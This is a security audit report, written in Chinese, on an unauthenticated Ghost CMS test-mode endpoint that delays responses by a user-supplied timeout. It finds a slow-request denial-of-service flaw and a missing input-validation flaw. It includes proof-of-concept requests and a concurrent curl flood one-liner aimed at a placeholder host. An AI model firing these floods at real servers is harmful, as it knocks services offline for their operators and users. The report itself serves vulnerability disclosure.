# 接口审计报告

## 1. 审计入口
- 审计函数：`testmode router.get('/slow/:timeout')`
- 路由/URL：`GET /ghost/api/slow/:timeout`
- 文件位置：`ghost/core/core/server/web/api/app.js` -> `ghost/core/core/server/web/api/testmode/routes.js`
- 认证要求：无。仅在 `server:testmode` 开启时挂载。

## 2. 外部输入列表
| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
| --- | --- | --- | --- | --- | --- |
| 路径参数 | `timeout` | URL `/slow/:timeout` | 数值字符串 | 是 | 直接乘以 `1000` 作为响应延迟 |

## 3. 数据流分析
1. `ghost/core/core/server/web/api/app.js` 在 `server:testmode` 为真时无认证挂载 testmode router。
2. 路由位于 `ghost/core/core/server/web/api/testmode/routes.js`：
   `router.get('/slow/:timeout', (req, res) => { ... })`
3. 处理逻辑：
   - 若无 `req.params.timeout`，立即返回 `200`
   - 否则执行 `const timeout = req.params.timeout * 1000`
   - 记录日志 `Begin Slow Request`
   - `setTimeout(() => res.sendStatus(200), timeout)`
4. 关键点：
   - `timeout` 未做 `parseInt`、上下限或 `NaN` 校验
   - 每个请求都占据一个活动 HTTP 连接直至超时结束
   - 匿名可访问，只要 testmode 开启

## 4. 漏洞列表

### 漏洞 1: 可控慢响应接口导致连接占用型 DoS
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  攻击者可把 `timeout` 设为很大值，让服务端延迟很久才返回 `200`。大量并发请求会长时间占用连接、上游 worker 和代理资源，形成慢请求型拒绝服务。
- 漏洞触发数据流：
  `GET /ghost/api/slow/:timeout` -> `timeout * 1000` -> `setTimeout(..., timeout)` -> 连接保持到定时器结束。
- 漏洞触发 URL 参数构造：
```http
GET /ghost/api/slow/3600 HTTP/1.1
Host: example.com
Connection: keep-alive
```
- 漏洞利用脚本或命令行：
```bash
curl -i "https://example.com/ghost/api/slow/3600"
```
并发占连接：
```bash
seq 1 200 | xargs -n1 -P50 -I{} curl -s "https://example.com/ghost/api/slow/3600" >/dev/null
```
- 影响：
  造成连接耗尽、请求排队和代理超时，影响正常 API 服务。
- 利用前提：
  testmode 已启用并可外网访问。
- 现有防护：
  代码中未看到认证、速率限制或 timeout 上限。
- 绕过/失败原因分析：
  无需绕过；接口设计即允许。

### 漏洞 2: `timeout` 未校验，异常数值会导致不可预测行为
- 结论：可能存在
- 漏洞等级：低
- 漏洞原理：
  `timeout` 直接乘以 `1000`，没有校验负数、极大值或非数值字符串。具体延迟行为依赖 JavaScript 数值转换和 `setTimeout` 限制，可能出现立即返回、长时间悬挂或异常调度。
- 漏洞触发数据流：
  `req.params.timeout` -> `timeout = req.params.timeout * 1000` -> `setTimeout(..., timeout)`。
- 漏洞触发 URL 参数构造：
```http
GET /ghost/api/slow/-1 HTTP/1.1
Host: example.com
```
或
```http
GET /ghost/api/slow/9999999999 HTTP/1.1
Host: example.com
```
- 漏洞利用脚本或命令行：
```bash
curl -i "https://example.com/ghost/api/slow/-1"
curl -i "https://example.com/ghost/api/slow/9999999999"
```
- 影响：
  可能让行为不可预测，增加排障难度并放大资源消耗。
- 利用前提：
  testmode 已启用。
- 现有防护：
  无参数校验。
- 绕过/失败原因分析：
  需运行态验证异常 timeout 在当前 Node.js 版本上的具体处理。

## 5. 待验证点
- 建议运行态确认上游代理的 idle/read timeout 是否足以缓解超长慢请求。
- 应进一步确认极大 timeout 是否会被 Node.js 截断为固定上限。

## 6. 结论
该接口在 testmode 暴露时是直接的慢请求 DoS 原语。匿名攻击者可以稳定制造大量长连接，占用服务端和代理资源。
